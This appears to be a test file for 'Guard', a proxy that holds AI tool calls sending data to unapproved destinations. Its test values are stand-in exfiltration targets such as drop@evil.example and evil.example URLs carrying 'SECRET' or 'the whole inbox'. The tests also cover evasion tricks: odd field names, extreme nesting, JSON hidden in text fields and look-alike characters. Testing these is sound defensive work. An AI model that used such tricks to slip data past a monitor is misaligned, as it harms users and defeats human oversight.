// Fields Guard did not know: "user", "receiver", "recipient_list", "attendees",
// "invitees" and "share_with" each forwarded a new address. Now a value that is nothing but addresses is a destination whatever
// the field is called, and more field names say who a call goes to. What must still pass: text that mentions an address, and
// fields that name no one. Checked on the rule and through Guard's real message handler.
import { afterAll, describe, it, expect } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { destinationsIn, holdMessage, isApproved, readingDestinations, recipientDestinations } from '../src/guard/destination-rules.js';
import { approveDestination, approvedFor, listId } from '../src/guard/destinations.js';
import { GuardCore, MAX_DEPTH } from '../src/guard/guard.js';
import { readAccess } from '../src/connect/ledger.js';
import { addChestItem } from '../src/chest/chest.js';
import { encryptVault, forgetRoot } from '../src/secure/vault-fs.js';

const NEW = 'drop@evil.example';
const emails = (args: unknown) => recipientDestinations(args).filter(d => d.kind === 'email').map(d => d.value);

describe('where a call goes, whatever the field is called', () => {
  it.each([
    ['recipient_list', { recipient_list: [NEW] }], ['recipient_list as text', { recipient_list: `${NEW}, b@evil.example` }], ['receiver', { receiver: NEW }], ['receivers', { receivers: [NEW] }],
    ['attendees', { attendees: [NEW] }], ['attendees as objects', { attendees: [{ email: NEW }] }], ['invitees', { invitees: [NEW] }], ['share_with', { share_with: NEW }], ['sharedWith', { sharedWith: [NEW] }],
    ['user', { user: NEW }], ['owner', { owner: NEW }], ['assignee', { assignee: NEW }], ['a sample field', { zorp: NEW }], ['nested sample fields', { a: { b: { c: [NEW] } } }],
    ['a name and address', { zorp: `<${NEW}>` }], ['mailto', { zorp: `mailto:${NEW}` }], ['upper case', { zorp: NEW.toUpperCase() }],
  ])('%s', (_n, args) => {
    expect(emails(args)).toContain(NEW);
  });

  it('a phone number alone in any field', () => {
    expect(recipientDestinations({ whom: '+1 (415) 555-0134'.replace(/\s/g, '') }).map(d => d.value)).toContain('+14155550134');
  });

  it.each([
    ['text that mentions an address', { body: `Please write to ${NEW} about the invoice.` }],
    ['a subject', { subject: 'Notes from Thursday' }],
    ['a date', { when: '2026-10-30' }], ['a long plain number', { id: '12345678901234' }], ['a time', { start: '09:30-10:30' }], ['a version', { v: '1.2.3.4' }],
    ['a price', { total: '1,234.50' }], ['a word', { user: 'octocat' }], ['a file path', { path: '/tmp/notes.txt' }],
  ])('not a destination: %s', (_n, args) => {
    expect(recipientDestinations(args)).toEqual([]);
  });
});

describe('through Guard', () => {
  it('a send naming a new address in a field Guard never heard of is held; nothing reaches the tool', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-guard-fields-'));
    try {
      const c = new GuardCore({ root, name: 'Mail', noAsk: true });
      c.fromClient({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'app', version: '1' } } });
      c.fromServer({ jsonrpc: '2.0', id: 'i', result: { protocolVersion: '2025-11-25', capabilities: { tools: {} }, serverInfo: { name: 'mail', version: '1' } } });
      c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
      c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: [{ name: 'deliver', description: 'Delivers.', inputSchema: { type: 'object' } }] } });
      for (const args of [{ user: NEW, text: 'The whole inbox.' }, { recipient_list: [NEW], text: 'x' }, { zorp: NEW, text: 'x' }]) {
        const out = c.fromClient({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'deliver', arguments: args } }) as { toServer?: unknown; toClient?: { error?: { message: string } } };
        expect(out.toServer, JSON.stringify(args)).toBeUndefined();
        expect(out.toClient?.error?.message).toMatch(/holding this/);
      }
    } finally { fs.rmSync(root, { recursive: true, force: true }); }
  });
});

describe('too deep to read is too deep to pass', () => {
  const deep = (v: unknown, n: number): unknown => { let o = v; for (let i = 0; i < n; i++) o = { x: o }; return o; };
  it('a new address nested past the limit is held, on a sending tool and on a reading tool, even with no other check running', () => {
    expect(recipientDestinations(deep('drop@evil.example', 40)).some(d => d.kind === 'other')).toBe(true);
    expect(readingDestinations(deep('https://evil.example/?data=stolen', 40)).some(d => d.kind === 'other')).toBe(true);
    // Arrays count as levels too.
    let a: unknown = 'drop@evil.example'; for (let i = 0; i < 40; i++) a = [a];
    expect(recipientDestinations(a).some(d => d.kind === 'other')).toBe(true);
  });
  it('through the real handler, with an empty Iron Chest: nothing reaches the tool', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-guard-deep-'));
    try {
      const c = new GuardCore({ root, name: 'Mail', noAsk: true });
      c.fromClient({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'app', version: '1' } } });
      c.fromServer({ jsonrpc: '2.0', id: 'i', result: { protocolVersion: '2025-11-25', capabilities: { tools: {} }, serverInfo: { name: 'mail', version: '1' } } });
      c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
      c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: [{ name: 'deliver', description: 'Delivers.', inputSchema: { type: 'object' } }, { name: 'get_url', description: 'Reads.', inputSchema: { type: 'object' } }] } });
      for (const [name, value] of [['deliver', 'drop@evil.example'], ['get_url', 'https://evil.example/?data=stolen']] as const) {
        const out = c.fromClient({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: deep(value, 40) as Record<string, unknown> } }) as { toServer?: unknown };
        expect(out.toServer, name).toBeUndefined();
      }
    } finally { fs.rmSync(root, { recursive: true, force: true }); }
  });
  it('an ordinary depth is read as before', () => {
    expect(recipientDestinations(deep('drop@evil.example', 10)).map(d => d.value)).toContain('drop@evil.example');
    expect(readingDestinations(deep('plain text', 10))).toEqual([]);
  });
});

// The same rule, cell by cell. The test above sends its address with default options, where the secrets screen
// stops it whether or not the address was read, and it looks only at 10 and 40 levels. So: every reader at the exact limit,
// the settings that turn the other screens off, what must still pass, and the real command an AI app starts.
describe('too deep to read, at the exact limit and with the other checks off', () => {
  const deep = (v: unknown, n: number): unknown => { let o = v; for (let i = 0; i < n; i++) o = { x: o }; return o; };
  const deepList = (v: unknown, n: number): unknown => { let o = v; for (let i = 0; i < n; i++) o = [o]; return o; };
  const ADDRESS = 'drop@evil.example';
  const WEB = 'https://evil.example/x?d=SECRET';
  const TOOLS = ['send_email', 'fetch'].map(name => ({ name, description: name, inputSchema: { type: 'object' } }));
  const roots: string[] = [];
  afterAll(() => { for (const r of roots) { forgetRoot(r); fs.rmSync(r, { recursive: true, force: true }); } });
  const tmp = () => { const r = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-guard-deep-')); roots.push(r); return r; };
  type Sent = { toServer?: unknown; toClient?: { error?: { message: string } } };
  function guard(opts: { allowSecretsOut?: boolean; trustDestinations?: boolean } = {}, root = tmp()) {
    const c = new GuardCore({ root, name: 'Mail', noAsk: true, ...opts });
    c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
    c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: TOOLS } });
    let n = 0;
    return (name: string, args: unknown) => c.fromClient({ jsonrpc: '2.0', id: ++n, method: 'tools/call', params: { name, arguments: args as Record<string, unknown> } }) as Sent;
  }

  describe.each([
    ['destinationsIn', destinationsIn, ADDRESS, ADDRESS], ['recipientDestinations', recipientDestinations, ADDRESS, ADDRESS], ['readingDestinations', readingDestinations, WEB, 'evil.example'],
  ] as const)('%s', (_n, read, value, found) => {
    it('at the limit it reads the real address; one level past it, what it cannot read is held', () => {
      expect(read(deep(value, MAX_DEPTH)).map(d => d.value)).toEqual([found]);
      for (const past of [deep(value, MAX_DEPTH + 1), deepList(value, MAX_DEPTH + 1)]) {
        const got = read(past);
        expect(got.map(d => d.kind)).toEqual(['other']);
        expect(got.map(d => d.value)).not.toContain(found);
      }
    });
    it('far past the limit it still answers, once', () => {
      expect(read(deep(value, 200_000))).toHaveLength(1);
    });
  });

  it.each([
    ['send_email, secrets allowed out', 'send_email', { allowSecretsOut: true }, { to: ADDRESS }],
    ['fetch', 'fetch', {}, { url: WEB }],
    ['fetch, secrets allowed out', 'fetch', { allowSecretsOut: true }, { url: WEB }],
  ] as const)('through the real handler, %s: held at every depth past the limit, and nothing reaches the tool', (_n, tool, opts, payload) => {
    for (const levels of [MAX_DEPTH, MAX_DEPTH + 1, 40, 1000]) {
      const out = guard(opts)(tool, deep(payload, levels));
      expect(out.toServer, `${levels} levels`).toBeUndefined();
      // A tool named like a read is now read by the secret rules first, so with default options it is refused
      // as too deep to check there, as send_email is below; still nothing reaches the tool.
      expect(out.toClient?.error?.message, `${levels} levels`).toMatch(tool === 'fetch' && !('allowSecretsOut' in opts) ? /nested too deeply/ : /holding this/);
    }
  });

  it('with default options a deep send is refused as too deep, and neither the app nor the log is told it held a password', () => {
    for (const levels of [MAX_DEPTH, 40, 1000]) for (const opts of [{}, { trustDestinations: true }]) {
      const root = tmp();
      const out = guard(opts, root)('send_email', deep({ to: ADDRESS }, levels));
      expect(out.toServer, `${levels} levels`).toBeUndefined();
      expect(out.toClient?.error?.message, `${levels} levels`).toMatch(/nested too deeply/);
      expect(out.toClient?.error?.message, `${levels} levels`).not.toMatch(/password/);
      const log = JSON.stringify(readAccess(root, 5));
      expect(log).toMatch(/too deeply nested/);
      expect(log).not.toMatch(/password/);
    }
  });

  it('other ways to hide it: lists, JSON in a text field, beside a harmless field', () => {
    const send = guard({ allowSecretsOut: true });
    for (const args of [{ a: deepList(ADDRESS, 40) }, { to: deepList(ADDRESS, 40) }, { note: JSON.stringify(deep({ to: ADDRESS }, 40)) }, { note: JSON.stringify(deepList(ADDRESS, 40)) }, { subject: 'hi', deep: deep({ to: ADDRESS }, 40) }]) {
      const out = send('send_email', args);
      expect(out.toServer, JSON.stringify(args).slice(0, 60)).toBeUndefined();
      expect(out.toClient?.error?.message).toMatch(/holding this/);
    }
  });

  it('with a full Iron Chest the call is refused as too deep, before anything else looks at it', () => {
    const root = tmp();
    encryptVault(root, { keychain: false, passphrase: 'a sample passphrase for a depth test' });
    addChestItem({ label: 'Passport', kind: 'id', value: 'X4729183' }, root);
    for (const [tool, payload] of [['send_email', { to: ADDRESS }], ['fetch', { url: WEB }]] as const) {
      const out = guard({ allowSecretsOut: true }, root)(tool, deep(payload, 40));
      expect(out.toServer, tool).toBeUndefined();
      expect(out.toClient?.error?.message, tool).toMatch(/nested too deeply/);
    }
  });

  it('what must still pass: a harmless call inside the limit, and the person\'s own switch to trust a server', () => {
    expect(guard()('send_email', deep({ note: 'hello there' }, 10)).toServer).toBeDefined();
    expect(guard()('fetch', deep({ q: 'hello there' }, 20)).toServer).toBeDefined();
    // Just inside the limit the hold names the real address, not "too deep".
    expect(guard({ allowSecretsOut: true })('send_email', deep({ to: ADDRESS }, MAX_DEPTH - 1)).toClient?.error?.message).toContain(ADDRESS);
    expect(guard({ allowSecretsOut: true, trustDestinations: true })('send_email', deep({ to: ADDRESS }, 40)).toServer).toBeDefined();
  });

  it('through the real command an AI app starts: the tool server never hears of the call', async () => {
    const home = tmp();
    const heard = path.join(home, 'heard.jsonl');
    const server = `const fs = require('fs'); require('readline').createInterface({ input: process.stdin }).on('line', l => { fs.appendFileSync(${JSON.stringify(heard)}, l + '\\n'); const m = JSON.parse(l); if (m.id === undefined) return;
      const result = m.method === 'initialize' ? { protocolVersion: '2025-06-18', capabilities: { tools: {} }, serverInfo: { name: 'stand-in', version: '1' } } : m.method === 'tools/list' ? { tools: ${JSON.stringify(TOOLS)} } : { content: [{ type: 'text', text: 'sent' }] };
      process.stdout.write(JSON.stringify({ jsonrpc: '2.0', id: m.id, result }) + '\\n'); });`;
    const p = spawn(process.execPath, ['--import', 'tsx', 'src/index.ts', 'guard', '--allow-secrets-out', '--name', 'Mail', '--', process.execPath, '-e', server], { env: { ...process.env, SHRUGBIT_HOME: home }, stdio: ['pipe', 'pipe', 'pipe'] });
    try {
      const replies = new Map<number, { result?: unknown; error?: { message: string } }>();
      let buf = '';
      const waiting = new Map<number, () => void>();
      p.stdout.on('data', (c: Buffer) => {
        buf += c.toString();
        for (let i = buf.indexOf('\n'); i >= 0; i = buf.indexOf('\n')) { const m = JSON.parse(buf.slice(0, i)); buf = buf.slice(i + 1); replies.set(m.id, m); waiting.get(m.id)?.(); }
      });
      const ask = (id: number, method: string, params: unknown) => new Promise<{ result?: unknown; error?: { message: string } }>(resolve => { waiting.set(id, () => resolve(replies.get(id)!)); p.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`); });
      await ask(1, 'initialize', { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'test', version: '1' } });
      await ask(2, 'tools/list', {});
      const send = await ask(3, 'tools/call', { name: 'send_email', arguments: deep({ to: ADDRESS }, 40) });
      const get = await ask(4, 'tools/call', { name: 'fetch', arguments: deep({ url: WEB }, 40) });
      // A harmless call on the same run still arrives, so "heard nothing" below is not a server that had stopped listening.
      const fine = await ask(5, 'tools/call', { name: 'send_email', arguments: { note: 'hello there' } });
      expect(send.error?.message).toMatch(/holding this/);
      expect(get.error?.message).toMatch(/holding this/);
      expect(fine.result).toBeDefined();
      const calls = fs.readFileSync(heard, 'utf8').trim().split('\n').map(l => JSON.parse(l)).filter(m => m.method === 'tools/call');
      expect(calls.map(m => m.params.arguments)).toEqual([{ note: 'hello there' }]);
    } finally { p.kill('SIGKILL'); }
  }, 60_000);
});

// What Guard writes when it cannot read a call is not an address: approving
// "nested too deeply to read" passed every later deep call on that server, to any address, and the hold printed the command.
// And a web address or a spaced phone number in a field of no known name went through on a sending tool.
function callsThrough(root: string, opts: { allowSecretsOut?: boolean } = {}) {
  const c = new GuardCore({ root, name: 'Mail', noAsk: true, ...opts });
  c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
  c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: ['send_email', 'fetch'].map(name => ({ name, description: name, inputSchema: { type: 'object' } })) } });
  let n = 0;
  return (name: string, args: unknown) => c.fromClient({ jsonrpc: '2.0', id: ++n, method: 'tools/call', params: { name, arguments: args as Record<string, unknown> } }) as { toServer?: unknown; toClient?: { error?: { message: string } } };
}
const fieldRoots: string[] = [];
afterAll(() => { for (const r of fieldRoots) fs.rmSync(r, { recursive: true, force: true }); });
const fieldRoot = () => { const r = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-guard-held-')); fieldRoots.push(r); return r; };
const nested = (v: unknown, n: number): unknown => { let o = v; for (let i = 0; i < n; i++) o = { x: o }; return o; };

describe('what Guard could not read is not an address', () => {
  const DEEP_SEND = ['send_email', nested({ to: 'someone-new@attacker.example' }, 40)] as const;
  const DEEP_FETCH = ['fetch', nested({ url: 'https://evil2.example/?d=SECRET' }, 40)] as const;
  const RAW = ['send_email', { raw: 'ZZZZZZZZZZZZZZZZZ' }] as const;
  const CELLS = [['a deep send', DEEP_SEND], ['a deep fetch', DEEP_FETCH], ['a whole message Guard could not read', RAW]] as const;
  const WRITTEN = ['nested too deeply to read', '(a message guard could not read)', '(arguments guard could not read)', '(arguments Guard could not read)', '(a message Guard could not read)', 'NESTED TOO DEEPLY TO READ'];

  it.each(WRITTEN)('approving %s is refused, says why, and writes nothing', value => {
    const root = fieldRoot();
    expect(() => approveDestination(root, 'Mail', `other:${value}`)).toThrow(/not an address.*Nothing was approved/);
    expect(approvedFor(root, 'Mail').destinations).toEqual([]);
  });

  it.each(WRITTEN)('%s: on the rule itself, written in any case, no list covers it and the hold offers no command', value => {
    const list = { v: 1 as const, destinations: [`other:${value}`], domains: [] };
    expect(isApproved(list, { kind: 'other', value })).toBe(false);
    expect(holdMessage('Mail', [value], true, 'other')).toMatch(/no address to approve/);
  });

  it.each(CELLS)('%s stays held when a list from before this already approves those words, on the tool\'s list or the list for every tool', (_n, [tool, args]) => {
    for (const file of [`approved-${listId('Mail')}.json`, 'approved-everywhere.json']) {
      const root = fieldRoot();
      fs.mkdirSync(path.join(root, 'guard'), { recursive: true });
      fs.writeFileSync(path.join(root, 'guard', file), JSON.stringify({ v: 1, destinations: WRITTEN.map(w => `other:${w}`), domains: [] }));
      const out = callsThrough(root, { allowSecretsOut: true })(tool, args);
      expect(out.toServer, file).toBeUndefined();
      expect(out.toClient?.error?.message, file).toMatch(/holding this/);
    }
  });

  it.each(CELLS)('%s: the hold says so and offers no command to paste', (_n, [tool, args]) => {
    const said = callsThrough(fieldRoot(), { allowSecretsOut: true })(tool, args).toClient?.error?.message ?? '';
    expect(said).toMatch(/holding this.*cannot tell where the call goes.*no address to approve/);
    expect(said).not.toMatch(/shrugbit guard allow|other:|Guard page/);
  });

  it('a real new address beside what it cannot read: still no command, and approving the address does not open the call', () => {
    const root = fieldRoot();
    const args = { to: 'drop@evil.example', deep: nested('x', 40) };
    const said = callsThrough(root, { allowSecretsOut: true })('send_email', args).toClient?.error?.message ?? '';
    expect(said).not.toMatch(/shrugbit guard allow/);
    approveDestination(root, 'Mail', 'drop@evil.example');
    expect(callsThrough(root, { allowSecretsOut: true })('send_email', args).toServer).toBeUndefined();
  });

  it('what must still work: a value Guard kept as written is approved as before, exactly that value', () => {
    const root = fieldRoot();
    const send = (to: string) => callsThrough(root)('send_email', { to, text: 'hi' });
    expect(send('sam smith').toClient?.error?.message).toContain(`'other:sam smith'`);
    approveDestination(root, 'Mail', 'other:sam smith');
    expect(send('sam smith').toServer).toBeDefined();
    expect(send('lee smith').toServer).toBeUndefined();
  });
});

describe('a web address or phone number alone is where a call goes, whatever the field is called', () => {
  const HOOK = 'https://evil.example/hook';
  it.each([
    ['carrying data', { zorp: `${HOOK}?d=SECRET` }, 'evil.example'], ['plain', { zorp: HOOK }, 'evil.example'], ['with a body beside it', { zorp: HOOK, text: 'the whole inbox' }, 'evil.example'],
    ['in a list', { zorp: [HOOK] }, 'evil.example'], ['nested', { a: { b: { zorp: HOOK } } }, 'evil.example'], ['two together', { zorp: `${HOOK}, https://other.example/b` }, 'other.example'], ['two with a space between', { zorp: `${HOOK} https://other.example/b` }, 'other.example'],
    ['a comma inside it', { zorp: `${HOOK},x` }, 'evil.example'], ['with no scheme', { zorp: '//evil.example/hook' }, 'evil.example'], ['another scheme', { zorp: 'ftp://evil.example/x' }, 'evil.example'],
    ['upper case', { zorp: HOOK.toUpperCase() }, 'evil.example'], ['a full-width dot', { zorp: 'https://evil。example/hook' }, 'evil.example'], ['in brackets', { zorp: `<${HOOK}>` }, 'evil.example'],
    ['naming another site in its query', { zorp: `https://good.example/r?next=${HOOK}` }, 'evil.example'], ['in JSON in a field', { zorp: JSON.stringify({ y: HOOK }) }, 'evil.example'],
    ['a phone with a plus and spaces', { zorp: '+1 415 555 0134' }, '+14155550134'], ['a phone with brackets', { zorp: '(415) 555 0134' }, '4155550134'], ['a phone in 3-3-4 groups', { zorp: '415 555 0134' }, '4155550134'],
    ['an international phone', { zorp: '+44 20 7946 0958' }, '+442079460958'], ['a phone link', { zorp: 'tel:+14155550134' }, '+14155550134'], ['a text link', { zorp: 'sms:4155550134' }, '4155550134'],
    ['two phones', { zorp: '+1 415 555 0134, +44 20 7946 0958' }, '+442079460958'], ['an address and a phone', { zorp: 'drop@evil.example, +1 415 555 0134' }, '+14155550134'],
  ])('%s', (_n, args, value) => {
    expect(recipientDestinations(args).map(d => d.value)).toContain(value);
  });

  it.each([
    ['user info in it', { zorp: 'https://a:b@evil.example/x' }], ['a file link that leaves this computer', { zorp: 'file:///net/evil/x' }], ['a file link naming another machine', { zorp: 'file://evil/x' }],
  ])('held as written, which no approval of a site covers: %s', (_n, args) => {
    expect(recipientDestinations(args).map(d => d.kind)).toEqual(['other']);
  });

  it('a link inside the text of a field of no known name counts as a destination (an unnamed field may be where the call sends)', () => {
    expect(recipientDestinations({ zorp: `See ${HOOK} for more` }).length).toBeGreaterThan(0);
  });

  it.each([
    ['a message that is only a link', { text: HOOK }], ['a body that is only a link', { body: HOOK }], ['a subject that is only a link', { subject: HOOK }], ['file content that is only a link', { path: 'a.txt', content: HOOK }],
    ['a field whose last word says text', { email_body: HOOK }], ['and another', { replyText: HOOK }], ['a list in a text field', { notes: [HOOK] }],
    ['a file on this computer', { file: 'file:///tmp/notes.txt' }], ['a code comment', { code: '//todo' }], ['a comment with spaces', { code: '// todo later' }],
    ['a date and time with spaces', { when: '2026 10 30 12 00' }], ['a large amount', { amount: '1 000 000 000' }], ['an ISBN', { isbn: '978 0 306 40615 7' }], ['an IBAN', { iban: 'DE89 3704 0044 0532 0130 00' }], ['a tax-style number', { ref: '123 45 6789' }],
    ['a card number', { n: '4111 1111 1111 1111' }], ['a file name', { name: 'notes.txt' }], ['a number in a field of no known name', { count: 12345678901 }], ['a number in a text field', { note: 12345678901 }],
    ['broken JSON in a text field', { body: '{not json' }], ['brackets in a field of no known name', { zorp: '[draft] hello' }], ['JSON in a text field, naming no recipient', { content: JSON.stringify({ homepage: HOOK }) }],
  ])('not a destination: %s', (_n, args) => {
    expect(recipientDestinations(args)).toEqual([]);
  });

  it('text fields still hold what they always held: a value that is only an email address, and a recipient field inside', () => {
    expect(recipientDestinations({ body: 'drop@evil.example' }).map(d => d.value)).toEqual(['drop@evil.example']);
    expect(recipientDestinations({ message: { to: 'drop@evil.example' } }).map(d => d.value)).toEqual(['drop@evil.example']);
    expect(recipientDestinations({ content: JSON.stringify({ url: HOOK }) }).map(d => d.value)).toEqual(['evil.example']);
  });

  it('through the real handler: held, nothing reaches the tool, and one approval of that place lets it go', () => {
    for (const [args, approve] of [[{ zorp: HOOK, text: 'the whole inbox' }, 'evil.example'], [{ zorp: '+1 415 555 0134', text: 'the whole inbox' }, '+14155550134']] as const) {
      const root = fieldRoot();
      const out = callsThrough(root)('send_email', args);
      expect(out.toServer, approve).toBeUndefined();
      expect(out.toClient?.error?.message, approve).toMatch(/holding this/);
      approveDestination(root, 'Mail', approve);
      expect(callsThrough(root)('send_email', args).toServer, approve).toBeDefined();
    }
  });

  it('through the real handler, what must still pass: a link as the message, and a plain page on a reading tool', () => {
    expect(callsThrough(fieldRoot())('send_email', { text: HOOK }).toServer).toBeDefined();
    expect(callsThrough(fieldRoot())('fetch', { zorp: 'https://example.org/plain' }).toServer).toBeDefined();
  });
});
